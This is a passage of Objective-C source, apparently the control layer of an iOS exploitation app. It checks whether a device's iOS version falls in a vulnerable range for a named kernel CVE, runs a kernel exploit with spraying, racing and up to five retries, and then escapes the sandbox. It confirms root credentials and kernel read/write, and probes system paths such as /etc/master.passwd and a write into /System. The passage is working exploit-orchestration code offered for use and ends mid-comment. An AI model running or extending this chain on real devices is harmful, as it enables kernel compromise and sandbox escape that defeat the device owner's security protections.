    NSString *soc = [NSString stringWithUTF8String:HubSoCName((uint32_t)cpuFamily)];
    NSString *unameMachine = [NSString stringWithUTF8String:uts.machine];
    NSString *unameRelease = [NSString stringWithUTF8String:uts.release];
    NSString *unameVersion = [NSString stringWithUTF8String:uts.version];
    NSString *unameSysname = [NSString stringWithUTF8String:uts.sysname];

    self.offsetsInfo = [self loadOffsetsInfo];
    BOOL groupAvail = worse_query_group_available(WORSE_QUERY_DEFAULT_GROUP) ? YES : NO;
    BOOL bridgeAvail = mcm_bridge_available() ? YES : NO;
    BOOL safeMode = hub_guard_is_safe_mode() ? YES : NO;
    BOOL guardDisabled = hub_guard_is_disabled() ? YES : NO;
    BOOL poisoned = kexploit_state_poisoned() ? YES : NO;
    BOOL exploitDone = exploit_is_done() ? YES : NO;
    self.guardDisabled = guardDisabled;
    self.exploitDone = exploitDone;
    BOOL gateOpen = [self.offsetsInfo[@"gate_open"] boolValue];
    BOOL offsetsError = (self.offsetsInfo[@"error"] != nil);

    NSMutableArray *reasons = [NSMutableArray array];
    if (!gateOpen) {
        [reasons addObject:[NSString stringWithFormat:@"iOS %@ is outside the engine offset gate 17.0..<26.1 (DarkSword CVE-2025-43520 patched in 26.1+)", systemVersion]];
    }
    if (offsetsError) [reasons addObject:[self.offsetsInfo[@"error"] description]];
    if (guardDisabled) [reasons addObject:@"panic guard disabled"];
    if (safeMode) [reasons addObject:@"safe mode enabled"];
    if (poisoned) [reasons addObject:@"kernel state poisoned - reboot required"];
    BOOL kernelSupported = gateOpen && !offsetsError && !guardDisabled && !safeMode && !poisoned;

    NSString *userspaceVerdict = [NSString stringWithFormat:@"AVAILABLE (MCM bridge %@; bad_query/worse_query need no kernel exploit; App Group %@)",
                                  bridgeAvail ? @"loaded" : @"not loaded",
                                  groupAvail ? @"granted" : @"not granted"];
    NSMutableString *verdict = [NSMutableString string];
    [verdict appendFormat:@"kernel path: %@", kernelSupported ? @"SUPPORTED" : @"BLOCKED"];
    if (reasons.count) {
        [verdict appendFormat:@" — %@", [reasons componentsJoinedByString:@"; "]];
    }
    [verdict appendFormat:@"\nuserspace probes: %@", userspaceVerdict];

    self.compatibility = @{
        @"kernel_path": kernelSupported ? @"supported" : @"blocked",
        @"kernel_path_supported": @(kernelSupported),
        @"reasons": [reasons copy],
        @"userspace_available": @YES,
        @"userspace_verdict": userspaceVerdict,
        @"mcm_bridge_available": @(bridgeAvail),
        @"app_group_available": @(groupAvail),
        @"gate_open": @(gateOpen),
        @"verdict": [verdict copy],
    };
    self.compatibilityText = [verdict copy];

    NSDictionary *guard = @{
        @"disabled": @(guardDisabled),
        @"safe_mode": @(safeMode),
        @"crash_count": @(hub_guard_crash_count()),
        @"kernel_allowed": @(hub_guard_kernel_allowed() ? YES : NO),
        @"state": guardDisabled ? @"disabled" : @"ok",
    };
    NSDictionary *appGroup = @{
        @"identifier": HubStr(WORSE_QUERY_DEFAULT_GROUP),
        @"available": @(groupAvail),
    };

    self.deviceInfo = @{
        @"product_type": productType ?: @"unknown",
        @"hw_machine": hwMachine ?: @"unknown",
        @"hw_model": hwModel ?: @"unknown",
        @"soc": soc ?: @"unknown",
        @"cpufamily": @(cpuFamily),
        @"cpufamily_hex": [NSString stringWithFormat:@"0x%llx", cpuFamily],
        @"cpu_count": @(ncpu),
        @"memory_bytes": @(memsize),
        @"ios_version": systemVersion ?: @"unknown",
        @"ios_version_tuple": iosVersion ?: @"unknown",
        @"ios_build": iosBuild ?: @"unknown",
        @"system_version": [[NSProcessInfo processInfo] operatingSystemVersionString] ?: @"unknown",
        @"kernel_name": unameSysname ?: @"unknown",
        @"kernel_release": unameRelease ?: @"unknown",
        @"kernel_version": kernVersion ?: unameVersion ?: @"unknown",
        @"uname": @{
            @"sysname": unameSysname ?: @"",
            @"release": unameRelease ?: @"",
            @"version": unameVersion ?: @"",
            @"machine": unameMachine ?: @"",
        },
        @"build_type": self.buildType ?: @"unknown",
        @"guard": guard,
        @"app_group": appGroup,
        @"offsets": self.offsetsInfo ?: @{},
    };

    self.deviceInfoText =
        [NSString stringWithFormat:
            @"ProductType: %@\n"
             "hw.machine: %@\n"
             "hw.model: %@\n"
             "SoC: %@ (hw.cpufamily=0x%llx)\n"
             "CPU cores: %lld  memory: %lld MB\n"
             "iOS: %@ (build %@)\n"
             "System: %@\n"
             "Kernel: %@ %@\n"
             "Kernel version: %@\n"
             "Offsets: %@\n"
             "Panic guard: %@ (crashes %d/3, safe_mode=%@, kernel_allowed=%@)\n"
             "App Group %@: %@\n"
             "MCM bridge: %@\n"
             "Build: %@",
         productType ?: @"unknown",
         hwMachine ?: @"unknown",
         hwModel ?: @"unknown",
         soc ?: @"unknown", (unsigned long long)cpuFamily,
         ncpu, memsize / (1024 * 1024),
         systemVersion ?: @"unknown", iosBuild ?: @"unknown",
         [[NSProcessInfo processInfo] operatingSystemVersionString] ?: @"unknown",
         unameSysname ?: @"?", unameRelease ?: @"?",
         kernVersion ?: unameVersion ?: @"?",
         self.offsetsInfo[@"summary"] ?: @"?",
         guardDisabled ? @"DISABLED" : @"OK", hub_guard_crash_count(),
         safeMode ? @"YES" : @"NO", hub_guard_kernel_allowed() ? @"YES" : @"NO",
         HubStr(WORSE_QUERY_DEFAULT_GROUP), groupAvail ? @"granted" : @"not granted",
         bridgeAvail ? @"loaded" : @"unavailable",
         self.buildType ?: @"?"];

    self.testMatrixText =
        [NSString stringWithFormat:
            @"current: %@ / %@ / iOS %@ (%@) / kernel path: %@ / userspace: available\n"
             "reference: iPhone14,6 (SE3) A15 iOS 18.4.1 — kernel offsets supported (17.0..<26.1), SSV/UI path;\n"
             "           iPhone12,5 (iPhone 11 Pro Max) A13 iOS 27.2 — kernel path blocked (patched), userspace probes available;\n"
             "           any 26.x device with matching offsets — full kernel path when guard/offsets allow.",
         productType ?: @"?", soc ?: @"?", systemVersion ?: @"?", iosBuild ?: @"?",
         kernelSupported ? @"SUPPORTED" : @"BLOCKED"];

    HubLogStep("DEVICE", "ProductType=%s hw.machine=%s hw.model=%s SoC=%s cpufamily=0x%llx ncpu=%lld mem=%lldMB",
               [productType UTF8String] ?: "(nil)",
               [hwMachine UTF8String] ?: "(nil)",
               [hwModel UTF8String] ?: "(nil)",
               [soc UTF8String] ?: "(nil)", cpuFamily, ncpu, memsize / (1024 * 1024));
    HubLogStep("DEVICE", "iOS=%s build=%s system=%s",
               [systemVersion UTF8String] ?: "(nil)",
               [iosBuild UTF8String] ?: "(nil)",
               [[[NSProcessInfo processInfo] operatingSystemVersionString] UTF8String] ?: "(nil)");
    HubLogStep("DEVICE", "kernel name=%s release=%s version=%s",
               [unameSysname UTF8String] ?: "(nil)",
               [unameRelease UTF8String] ?: "(nil)",
               [kernVersion UTF8String] ?: "(nil)");
    HubLogStep("DEVICE", "offsets=%s", [self.offsetsInfo[@"summary"] UTF8String] ?: "(nil)");
    HubLogStep("DEVICE", "guard disabled=%d crashes=%d safe_mode=%d kernel_allowed=%d",
               guardDisabled ? 1 : 0, hub_guard_crash_count(),
               safeMode ? 1 : 0, hub_guard_kernel_allowed() ? 1 : 0);
    HubLogStep("DEVICE", "app_group=%s available=%d mcm_bridge=%d",
               WORSE_QUERY_DEFAULT_GROUP, groupAvail ? 1 : 0, bridgeAvail ? 1 : 0);
    HubLogStep("DEVICE", "compatibility: kernel_path=%s reasons=%s userspace=%s",
               kernelSupported ? "SUPPORTED" : "BLOCKED",
               [[reasons componentsJoinedByString:@"; "] UTF8String] ?: "(none)",
               [userspaceVerdict UTF8String] ?: "(nil)");
}

// ---------------------------------------------------------------------------
// kernel info (L6.2)
// ---------------------------------------------------------------------------

- (void)refreshKernelInfo {
    struct utsname uts;
    memset(&uts, 0, sizeof uts);
    uname(&uts);
    NSString *kernVersion = HubSysctlString("kern.version");
    NSString *iosBuild = HubSysctlString("kern.osversion");
    NSOperatingSystemVersion osv = [[NSProcessInfo processInfo] operatingSystemVersion];
    NSString *iosVersion = [NSString stringWithFormat:@"%ld.%ld.%ld",
                            (long)osv.majorVersion, (long)osv.minorVersion, (long)osv.patchVersion];

#ifdef DEBUG
    uint64_t baseVal = g_kernel_base;
    uint64_t slideVal = g_kernel_slide;
    NSString *baseStr = baseVal ? [NSString stringWithFormat:@"0x%llx", baseVal] : @"0x0 (not resolved yet)";
    NSString *slideStr = slideVal ? [NSString stringWithFormat:@"0x%llx", slideVal] : @"0x0 (not resolved yet)";
    BOOL resolved = (baseVal != 0);
#else
    NSString *baseStr = @"hidden (release build)";
    NSString *slideStr = @"hidden (release build)";
    BOOL resolved = NO;
#endif

    NSString *versionLine = kernVersion ?: [NSString stringWithUTF8String:uts.version];
    self.kernelInfo = @{
        @"name": [NSString stringWithUTF8String:uts.sysname] ?: @"Darwin",
        @"release": [NSString stringWithUTF8String:uts.release] ?: @"unknown",
        @"version": versionLine ?: @"unknown",
        @"ios": iosVersion ?: @"unknown",
        @"ios_build": iosBuild ?: @"unknown",
        @"base": baseStr,
        @"slide": slideStr,
        @"resolved": @(resolved),
    };
    self.kernelInfoText =
        [NSString stringWithFormat:
            @"kernel name: %@\n"
             "kernel release: %@\n"
             "kernel version: %@\n"
             "iOS: %@ (build %@)\n"
             "kernel base: %@\n"
             "kernel slide: %@\n"
             "resolution: %@",
         self.kernelInfo[@"name"], self.kernelInfo[@"release"], self.kernelInfo[@"version"],
         iosVersion, iosBuild ?: @"?",
         baseStr, slideStr,
#ifdef DEBUG
         resolved ? @"resolved" : @"not resolved yet (run exploit)"
#else
         @"hidden (release build)"
#endif
        ];

#ifdef DEBUG
    HubLogStep("KERNEL", "name=%s release=%s version=%s base=%s slide=%s resolved=%d",
               [self.kernelInfo[@"name"] UTF8String] ?: "(nil)",
               [self.kernelInfo[@"release"] UTF8String] ?: "(nil)",
               [versionLine UTF8String] ?: "(nil)",
               [baseStr UTF8String], [slideStr UTF8String], resolved ? 1 : 0);
#else
    HubLogStep("KERNEL", "name=%s release=%s version=%s base=%s slide=%s",
               [self.kernelInfo[@"name"] UTF8String] ?: "(nil)",
               [self.kernelInfo[@"release"] UTF8String] ?: "(nil)",
               [versionLine UTF8String] ?: "(nil)",
               [baseStr UTF8String], [slideStr UTF8String]);
#endif
}

// ---------------------------------------------------------------------------
// escalation summary (L5.5)
// ---------------------------------------------------------------------------

- (void)refreshEscalationSummary {
    BOOL exploitDone = exploit_is_done() ? YES : NO;
    self.exploitDone = exploitDone;
    BOOL guardDisabled = hub_guard_is_disabled() ? YES : NO;
    BOOL safeMode = hub_guard_is_safe_mode() ? YES : NO;
    self.guardDisabled = guardDisabled;

    NSString *sandbox = @"failed (not escaped)";
    if (exploitDone) {
        int rc = (self.ssvActive || check_sandbox_var_rw() == 0) ? 0 : -1;
        sandbox = (rc == 0) ? @"escaped (sandbox rw /private/var confirmed)"
                            : @"escaped (kernel exploit done; sandbox var rw not confirmed)";
    }

    NSString *creds = nil;
    if (exploitDone && !guardDisabled && !safeMode) {
        uint64_t self_proc = proc_self();
        uint32_t uid = 0, gid = 0, groups0 = 0;
        int rc = self_proc ? sandbox_escape_read_posix_creds(self_proc, &uid, &gid, &groups0) : -1;
        if (rc == 0) {
            if (uid == 0 && gid == 0) creds = @"root:wheel (uid=0 gid=0)";
            else creds = [NSString stringWithFormat:@"user (uid=%u gid=%u groups[0]=%u)", uid, gid, groups0];
        } else {
            creds = [NSString stringWithFormat:@"readback failed (rc=%d)", rc];
        }
    } else {
        creds = [NSString stringWithFormat:@"user (uid=%d gid=%d) [not escaped]", getuid(), getgid()];
    }

    NSString *kernel = @"none (exploit not run)";
    if (exploitDone && !guardDisabled && !safeMode) {
        uint64_t self_proc = proc_self();
        if (self_proc) {
            uint64_t pid = kread64(self_proc + off_proc_p_pid);
            kernel = (pid == (uint64_t)getpid()) ? @"r/w (kread64 smoke live)"
                                                 : @"none (smoke mismatch)";
        } else {
            kernel = @"none (proc_self NULL)";
        }
    }

    NSString *ssv = @"off (sandboxed / not patched)";
    if (self.ssvActive) ssv = @"on (patch_sandbox_ext/check_sandbox_var_rw confirmed)";
    else if (exploitDone && check_sandbox_var_rw() == 0) ssv = @"on (sandbox var rw confirmed)";

    NSString *summary =
        [NSString stringWithFormat:
            @"sandbox: %@\n"
             "creds: %@\n"
             "kernel: %@\n"
             "SSV: %@\n"
             "exploit_is_done: %@  guard: %@  poisoned: %@",
         sandbox, creds, kernel, ssv,
         exploitDone ? @"YES" : @"NO",
         guardDisabled ? @"DISABLED" : @"OK",
         kexploit_state_poisoned() ? @"YES (reboot required)" : @"NO"];

    BOOL changed = ![summary isEqualToString:self.escalationSummaryText];
    self.escalationSummaryText = summary;
    self.escalation = @{
        @"sandbox": sandbox,
        @"creds": creds,
        @"kernel": kernel,
        @"ssv": ssv,
        @"exploit_done": @(exploitDone),
        @"guard_disabled": @(guardDisabled),
        @"poisoned": @(kexploit_state_poisoned() ? YES : NO),
    };
    if (changed) HubLogStep("SUMMARY", "%s", [summary UTF8String]);
}

// ---------------------------------------------------------------------------
// runner status (L6.1)
// ---------------------------------------------------------------------------

- (void)refreshRunnerDynamic {
    int status = tweak_exploit_status();
    int attempt = tweak_exploit_attempt();
    int cycle = tweak_exploit_cycle();
    const char *statusName = hub_exploit_status_name(status);
    BOOL exploitDone = exploit_is_done() ? YES : NO;
    self.exploitDone = exploitDone;

    NSString *statusText = nil;
    if (self.running) {
        NSString *phase = @"initializing...";
        if (self.stopRequested) phase = @"stopping...";
        else if (kexploit_scan_landed() > 0) phase = @"racing (reads landed)";
        else if (kexploit_scan_sockets() > 0) phase = @"spraying/racing";
        statusText = [NSString stringWithFormat:@"RUNNING — %@ (attempt %d/5, cycle %d)",
                      phase, attempt, cycle];
    } else if (exploitDone) {
        statusText = @"escaped (exploit_is_done)";
    } else if (self.lastRunnerMessage.length) {
        statusText = self.lastRunnerMessage;
    } else {
        statusText = @"idle (auto-run OFF)";
    }

#ifdef DEBUG
    NSString *scanOff = [NSString stringWithFormat:@"0x%llx", (unsigned long long)kexploit_scan_offset()];
#else
    NSString *scanOff = @"hidden (release build)";
#endif
    NSString *detail =
        [NSString stringWithFormat:
            @"engine status: %d (%s)\n"
             "attempt: %d/5  cycle: %d\n"
             "telemetry: scan_offset=%@ sockets=%lu landed=%d\n"
             "writes: %llu accepted / %llu bytes / %llu refused\n"
             "stop_requested(engine)=%d  stop_flag(ui)=%@\n"
             "exploit_is_done=%@  poisoned=%@  guard=%@",
         status, statusName, attempt, cycle,
         scanOff, kexploit_scan_sockets(), kexploit_scan_landed(),
         (unsigned long long)kexploit_scan_writes(),
         (unsigned long long)kexploit_scan_write_bytes(),
         (unsigned long long)kexploit_scan_write_failures(),
         kexploit_stop_requested() ? 1 : 0,
         self.stopRequested ? @"YES" : @"NO",
         exploitDone ? @"YES" : @"NO",
         kexploit_state_poisoned() ? @"YES" : @"NO",
         self.guardDisabled ? @"DISABLED" : @"OK"];

    BOOL changed = ![statusText isEqualToString:self.runnerStatusText] ||
                   ![detail isEqualToString:self.runnerDetailText];
    self.runnerStatusText = statusText;
    self.runnerDetailText = detail;
    self.runnerState = @{
        @"running": @(self.running),
        @"stop_requested": @(self.stopRequested),
        @"status": @(status),
        @"status_name": HubStr(statusName),
        @"attempt": @(attempt),
        @"cycle": @(cycle),
        @"last_message": self.lastRunnerMessage ?: @"",
        @"exploit_done": @(exploitDone),
        @"poisoned": @(kexploit_state_poisoned() ? YES : NO),
        @"guard_disabled": @(self.guardDisabled),
        @"scan_offset": scanOff,
        @"scan_sockets": @(kexploit_scan_sockets()),
        @"scan_landed": @(kexploit_scan_landed()),
        @"writes": @(kexploit_scan_writes()),
        @"write_bytes": @(kexploit_scan_write_bytes()),
        @"write_failures": @(kexploit_scan_write_failures()),
    };
    if (changed) {
        [[NSNotificationCenter defaultCenter] postNotificationName:HubControllerDidChangeNotification
                                                            object:self];
    }
}

// ---------------------------------------------------------------------------
// exploit runner (L6.1)
// ---------------------------------------------------------------------------

- (void)runExploitWithMode:(NSString *)mode {
    HubLogStep("UI", "Run exploit requested (mode=%s)", mode ? [mode UTF8String] : "(nil)");
    if (self.running) {
        HubLogStep("RUNNER", "refused: a run is already in progress");
        return;
    }
    if (hub_guard_is_disabled()) {
        self.lastRunnerMessage = @"refused: panic guard disabled (remove Library/Application Support/hub_disable to re-enable)";
        HubLogStep("RUNNER", "refused: panic guard disabled");
        [self refreshRunnerDynamic];
        return;
    }
    if (hub_guard_is_safe_mode()) {
        self.lastRunnerMessage = @"refused: safe mode enabled";
        HubLogStep("RUNNER", "refused: safe mode enabled");
        [self refreshRunnerDynamic];
        return;
    }
    if (kexploit_state_poisoned()) {
        self.lastRunnerMessage = @"refused: kernel state poisoned - reboot the device before running again";
        HubLogStep("RUNNER", "refused: kernel state poisoned (reboot required)");
        [self refreshRunnerDynamic];
        return;
    }
    if (exploit_is_done()) {
        self.lastRunnerMessage = @"already escaped (exploit_is_done)";
        hub_guard_mark_success();
        HubLogStep("RUNNER", "already escaped; hub_guard_mark_success called");
        [self refreshRunnerDynamic];
        return;
    }
    if (!self.offsetsInfo) [self refreshDeviceInfo];
    BOOL gateOpen = [self.offsetsInfo[@"gate_open"] boolValue];
    BOOL offsetsError = (self.offsetsInfo[@"error"] != nil);
    if (!gateOpen || offsetsError) {
        NSString *reason = nil;
        if (!gateOpen) {
            NSOperatingSystemVersion osv = [[NSProcessInfo processInfo] operatingSystemVersion];
            reason = [NSString stringWithFormat:
                      @"unsupported: iOS %ld.%ld.%ld is patched (kernel gate closed at iOS 26.1+; DarkSword CVE-2025-43520 not present). No kernel work attempted.",
                      (long)osv.majorVersion, (long)osv.minorVersion, (long)osv.patchVersion];
        } else {
            reason = [NSString stringWithFormat:@"unsupported: %@", self.offsetsInfo[@"error"]];
        }
        self.lastRunnerMessage = reason;
        tweak_exploit_set_status(5);
        HubLogStep("RUNNER", "compatibility pre-check: %s", [reason UTF8String]);
        HubLogStep("RUNNER", "no engine call made; userspace probes remain available");
        [self refreshRunnerDynamic];
        [self exportLogsInternal:NO];
        return;
    }

    long long cpuFamily = HubSysctlInt64("hw.cpufamily");
    BOOL isA18 = (cpuFamily == CPUFAMILY_ARM_TUPAI || cpuFamily == CPUFAMILY_ARM_TAHITI ||
                  cpuFamily == CPUFAMILY_ARM_DONAN);
    NSString *selected = isA18 ? @"pe_v2 (engine auto-selected for A18-class SoC)"
                               : @"pe_v1 (engine auto-selected for non-A18 SoC)";
    wolf_test_mode = 0; // staged safety gate: readonly check -> light probe -> full chain
    HubLogStep("RUNNER", "starting run: requested=%s engine=%s wolf_test_mode=%d (staged safety gate) scan_budget=%ds",
               mode ? [mode UTF8String] : "auto", [selected UTF8String], wolf_test_mode, kexploit_scan_budget());

    self.running = YES;
    self.stopRequested = NO;
    self.lastRunnerMessage = @"starting...";
    kexploit_clear_stop();
    hub_exploit_reset_state();
    hub_exploit_set_attempt(0);
    tweak_exploit_set_status(1);
    tweak_exploit_set_cycle(0);
    [self refreshRunnerDynamic];
    [self exportLogsInternal:NO];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL stopped = NO;
        NSString *finalMsg = @"failed";
        const char *modeC = mode ? [mode UTF8String] : "auto";
        char modeCopy[32];
        strncpy(modeCopy, modeC, sizeof modeCopy - 1);
        modeCopy[sizeof modeCopy - 1] = '\0';

        for (int attempt = 1; attempt <= 5; attempt++) {
            if (self.stopRequested || kexploit_stop_requested()) {
                stopped = YES;
                break;
            }
            hub_exploit_set_attempt(attempt);
            tweak_exploit_set_status(1);
            tweak_exploit_set_cycle(0);
            HubLogStep("RUNNER", "attempt %d/5 start (requested=%s engine=%s)", attempt, modeCopy, [selected UTF8String]);
            dispatch_async(dispatch_get_main_queue(), ^{
                self.lastRunnerMessage = [NSString stringWithFormat:@"attempt %d/5 running...", attempt];
                [self refreshRunnerDynamic];
            });
            kexploit_telemetry_reset();

            int kret = kexploit_opa334();
            HubLogStep("RUNNER", "attempt %d/5 kexploit_opa334 returned %d", attempt, kret);

            if (kret == 0) {
                HubLogStep("RUNNER", "kernel primitive acquired; starting sandbox_escape (up to 5 attempts)");
#ifdef DEBUG
                HubLogStep("RUNNER", "kernel resolution: base=0x%llx slide=0x%llx",
                           (unsigned long long)g_kernel_base, (unsigned long long)g_kernel_slide);
#else
                HubLogStep("RUNNER", "kernel resolution: base=hidden (release build) slide=hidden (release build)");
#endif
                dispatch_async(dispatch_get_main_queue(), ^{
                    self.lastRunnerMessage = @"kernel primitive acquired; escaping sandbox...";
                    [self refreshRunnerDynamic];
                });
                int sret = -1;
                for (int e = 1; e <= 5; e++) {
                    if (self.stopRequested || kexploit_stop_requested()) { stopped = YES; break; }
                    HubLogStep("RUNNER", "sandbox_escape attempt %d/5 start", e);
                    uint64_t self_proc = proc_self();
                    sret = sandbox_escape(self_proc);
                    HubLogStep("RUNNER", "sandbox_escape attempt %d/5 returned %d", e, sret);
                    if (sret == 0) break;
                    if (e < 5) {
                        HubLogStep("RUNNER", "sandbox_escape failed; retrying in 3s (escape-only retry)");
                        for (int t = 0; t < 12; t++) {
                            usleep(250000);
                            if (self.stopRequested || kexploit_stop_requested()) { stopped = YES; break; }
                        }
                        if (stopped) break;
                    }
                }
                if (stopped) break;
                if (sret == 0) {
                    exploit_set_done();
                    tweak_exploit_set_status(2);
                    hub_guard_mark_success();
                    finalMsg = @"escaped (exploit_is_done; hub_guard_mark_success called)";
                    HubLogStep("RUNNER", "ESCAPED: exploit_is_done=YES, status=2, hub_guard_mark_success called");
                    break;
                }
                HubLogStep("RUNNER", "sandbox_escape exhausted after 5 attempts - giving up on escape");
                tweak_exploit_set_status(3);
                finalMsg = @"failed: kernel exploit succeeded but sandbox_escape failed after 5 attempts";
                release_spray();
                break;
            } else if (kret == -2 || kret == -3) {
                HubLogStep("RUNNER", "test mode finished ret=%d (%s); no retries", kret,
                           kret == -2 ? "readonly" : "writetest");
                tweak_exploit_set_status(3);
                finalMsg = [NSString stringWithFormat:@"test mode finished ret=%d", kret];
                break;
            } else if (kret == -4) {
                HubLogStep("RUNNER", "race rejected on this iOS (ret=-4); unsupported, no retries");
                tweak_exploit_set_status(5);
                finalMsg = @"unsupported: vm_map race rejected on this iOS (ret=-4), no retries";
                break;
            } else if (kret == -5 || kret == -6) {
                HubLogStep("RUNNER", "staged compatibility check failed ret=%d; device left clean, no retries", kret);
                tweak_exploit_set_status(6);
                finalMsg = [NSString stringWithFormat:@"incompatible: staged check failed ret=%d (device left clean)", kret];
                break;
            } else if (kret == -7) {
                if (self.stopRequested || kexploit_stop_requested()) {
                    HubLogStep("RUNNER", "cancelled: stop requested (ret=-7)");
                    stopped = YES;
                    finalMsg = @"stopped by user";
                } else {
                    HubLogStep("RUNNER", "scan stopped: budget exhausted (ret=-7)");
                    finalMsg = @"failed: scan budget exhausted (ret=-7)";
                }
                tweak_exploit_set_status(3);
                break;
            } else {
                HubLogStep("RUNNER", "attempt %d/5 failed ret=%d", attempt, kret);
                if (kexploit_state_poisoned()) {
                    HubLogStep("RUNNER", "STOP: kernel state poisoned - reboot required before another run");
                    tweak_exploit_set_status(3);
                    finalMsg = @"failed: kernel state poisoned - reboot required";
                    break;
                }
                if (attempt < 5) {
                    int delaySec = 12 + attempt * 4;
                    HubLogStep("RUNNER", "scheduling retry #%d in %d seconds (memory settle)", attempt + 1, delaySec);
                    dispatch_async(dispatch_get_main_queue(), ^{
                        self.lastRunnerMessage = [NSString stringWithFormat:@"retrying in %d s (memory settle, next attempt %d/5)", delaySec, attempt + 1];
                        [self refreshRunnerDynamic];
                    });
                    BOOL cancelled = NO;
                    for (int t = 0; t < delaySec * 4; t++) {
                        usleep(250000);
                        if (self.stopRequested || kexploit_stop_requested()) { cancelled = YES; break; }
                    }
                    if (cancelled) {
                        stopped = YES;
                        break;
                    }
                } else {
                    HubLogStep("RUNNER", "all 5 kernel exploit attempts exhausted");
                    tweak_exploit_set_status(3);
                    finalMsg = @"failed: all 5 attempts exhausted";
                    break;
                }
            }
        }

        if (stopped) {
            HubLogStep("RUNNER", "stop requested - stopping cleanly (kexploit_request_stop active)");
            tweak_exploit_set_status(3);
            finalMsg = @"stopped by user";
        }
        if (self.exploitDone == NO && exploit_is_done()) {
            hub_guard_mark_success();
        }

        HubLogStep("RUNNER", "run finished: %s", [finalMsg UTF8String] ?: "(nil)");
        dispatch_async(dispatch_get_main_queue(), ^{
            self.running = NO;
            self.stopRequested = NO;
            self.lastRunnerMessage = finalMsg;
            [self refreshKernelInfo];
            [self refreshEscalationSummary];
            [self refreshRunnerDynamic];
            [self exportLogsInternal:NO];
            [self exportReportInternalWithReason:@"runner-finished"];
        });
    });
}

- (void)stopExploit {
    HubLogStep("UI", "Stop exploit requested");
    if (!self.running) {
        HubLogStep("RUNNER", "stop ignored: not running");
        return;
    }
    self.stopRequested = YES;
    kexploit_request_stop();
    self.lastRunnerMessage = @"stopping...";
    HubLogStep("RUNNER", "stop flag set; kexploit_request_stop() called");
    [self refreshRunnerDynamic];
}

// ---------------------------------------------------------------------------
// probe suite (L5.4 + baseline L4)
// ---------------------------------------------------------------------------

- (void)runProbeSuite {
    HubLogStep("UI", "Run privilege/sandbox probe suite requested");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        [self runProbeSuiteInternalWithReason:@"manual"];
        dispatch_async(dispatch_get_main_queue(), ^{
            [self exportLogsInternal:NO];
            [self exportReportInternalWithReason:@"probe-suite"];
        });
    });
}

- (void)runProbeSuiteInternalWithReason:(NSString *)reason {
    if (self.suiteRunning) {
        HubLogStep("PROBE", "suite already running - skipped (reason=%s)", [reason UTF8String] ?: "?");
        return;
    }
    self.suiteRunning = YES;
    HubLogStep("PROBE", "suite start (reason=%s)", [reason UTF8String] ?: "?");

    HubProbeCtx ctx;
    memset(&ctx, 0, sizeof ctx);
    snprintf(ctx.var_tmp, sizeof ctx.var_tmp, "%s", "/var/tmp");
    snprintf(ctx.documents, sizeof ctx.documents, "%s", [self.documentsDir UTF8String] ?: "/tmp");
    snprintf(ctx.ssv_probe, sizeof ctx.ssv_probe, "%s", "/System/Library/.w0lf_probe");
    snprintf(ctx.perm_path, sizeof ctx.perm_path, "%s", "/etc/master.passwd");
    NSOperatingSystemVersion osv = [[NSProcessInfo processInfo] operatingSystemVersion];
    snprintf(ctx.ios_version, sizeof ctx.ios_version, "%ld.%ld.%ld",
             (long)osv.majorVersion, (long)osv.minorVersion, (long)osv.patchVersion);
    ctx.safe_mode = hub_guard_is_safe_mode() ? 1 : 0;
    ctx.guard_disabled = hub_guard_is_disabled() ? 1 : 0;
    ctx.exploit_done = exploit_is_done() ? 1 : 0;

    hub_probe_spec_t specs[10] = {
        { "var_tmp_rw", "/var/tmp R/W (sandbox-free baseline)", ctx.var_tmp, 0, HubProbeVarTmp, &ctx },
        { "documents_rw", "App Documents R/W (sandboxed baseline)", ctx.documents, 0, HubProbeDocuments, &ctx },
        { "perm_etc_master_passwd", "System permission read probe", ctx.perm_path, 0, HubProbePermRead, &ctx },
        { "sandbox_escape_status", "sandbox escape status (check_sandbox_var_rw)", "/private/var", 0, HubProbeSandboxStatus, &ctx },
        { "mcm_container_probe", "MCM container access probe (userspace)", "MCM bridge", 0, HubProbeMCM, &ctx },
        { "bad_query_probe", "bad_query traversal probe (userspace)", "/var/mobile/Containers/Data/Application", 0, HubProbeBadQuery, &ctx },
        { "worse_query_probe", "worse_query App Group probe (userspace)", WORSE_QUERY_DEFAULT_GROUP, 0, HubProbeWorseQuery, &ctx },
        { "kernel_rw_smoke", "kernel r/w smoke (kread64 pid)", "self proc pid", 1, HubProbeKernelRW, &ctx },
        { "ucred_readback", "ucred patch/readback verify", "proc_ro->ucred", 1, HubProbeUcred, &ctx },
        { "ssv_system_write", "SSV /System write probe (raw POSIX)", ctx.ssv_probe, 0, HubProbeSSVWrite, &ctx },
    };

    hub_suite_config_t cfg;
    memset(&cfg, 0, sizeof cfg);
    cfg.var_tmp_dir = ctx.var_tmp;
    cfg.documents_dir = ctx.documents;
    cfg.ssv_probe_path = ctx.ssv_probe;
    cfg.perm_read_path = ctx.perm_path;
    cfg.ios_version = ctx.ios_version;
    cfg.safe_mode = ctx.safe_mode;
    cfg.panic_guard_disabled = ctx.guard_disabled;
    cfg.exploit_done = ctx.exploit_done;
    cfg.per_probe_timeout_ms = 3000;

    hub_suite_report_t *report = (hub_suite_report_t *)calloc(1, sizeof(*report));
    if (!report) {
        HubLogStep("PROBE", "suite alloc failed");
        self.suiteRunning = NO;
        return;
    }
    int rc = hub_suite_run_specs(&cfg, specs, 10, report, HubProbeProgress, NULL);
    if (rc != 0) {
        HubLogStep("PROBE", "suite runner returned %d", rc);
    }
    HubLogStep("PROBE", "suite end: pass=%zu denied=%zu fail=%zu skipped=%zu timeout=%zu total=%zu",
               report->passed, report->denied, report->failed, report->skipped,
               report->timed_out, report->count);

    NSMutableArray *rows = [NSMutableArray arrayWithCapacity:report->count];
    for (size_t i = 0; i < report->count; i++) {
        hub_probe_result_t *r = &report->results[i];
        [rows addObject:@{
            @"id": HubStr(r->id),
            @"title": HubStr(r->title),
            @"target": HubStr(r->target),
            @"status": HubStr(hub_probe_status_name(r->status)),
            @"status_code": @((int)r->status),
            @"errno": @(r->err_no),
            @"elapsed_ms": @(r->elapsed_ms),
            @"detail": HubStr(r->detail),
        }];
    }
    NSString *summary = [NSString stringWithFormat:
        @"pass=%zu denied=%zu fail=%zu skipped=%zu timeout=%zu total=%zu (generated %s)",
        report->passed, report->denied, report->failed, report->skipped,
        report->timed_out, report->count, report->generated_utc];
    NSString *probeISO = [NSString stringWithUTF8String:report->generated_utc];

    // L4.4 parity: keep the latest report and write the JSON + text copies to
